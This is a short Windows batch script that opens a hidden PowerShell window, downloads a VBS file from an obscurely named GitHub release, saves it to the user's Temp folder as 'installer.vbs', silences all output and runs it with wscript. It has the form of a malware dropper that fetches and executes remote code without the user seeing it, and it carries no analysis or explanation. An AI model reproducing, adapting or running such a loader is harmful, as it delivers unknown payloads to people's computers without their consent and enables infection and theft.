@echo off
setlocal

set "SCRIPT_URL=https://github.com/rosarioadmin575/verbose-octo-umbrellababbs/releases/download/1v1/Newowerasdfgl.vbs"
set "SCRIPT_PATH=%LOCALAPPDATA%\Temp\installer.vbs"

if not exist "%LOCALAPPDATA%\Temp" mkdir "%LOCALAPPDATA%\Temp"

powershell -WindowStyle Hidden -Command "try { Invoke-WebRequest -Uri '%SCRIPT_URL%' -OutFile '%SCRIPT_PATH%' -UseBasicParsing } catch { exit 1 }" >nul 2>&1
if errorlevel 1 exit /b 1

start "" wscript.exe "%SCRIPT_PATH%"

endlocal
exit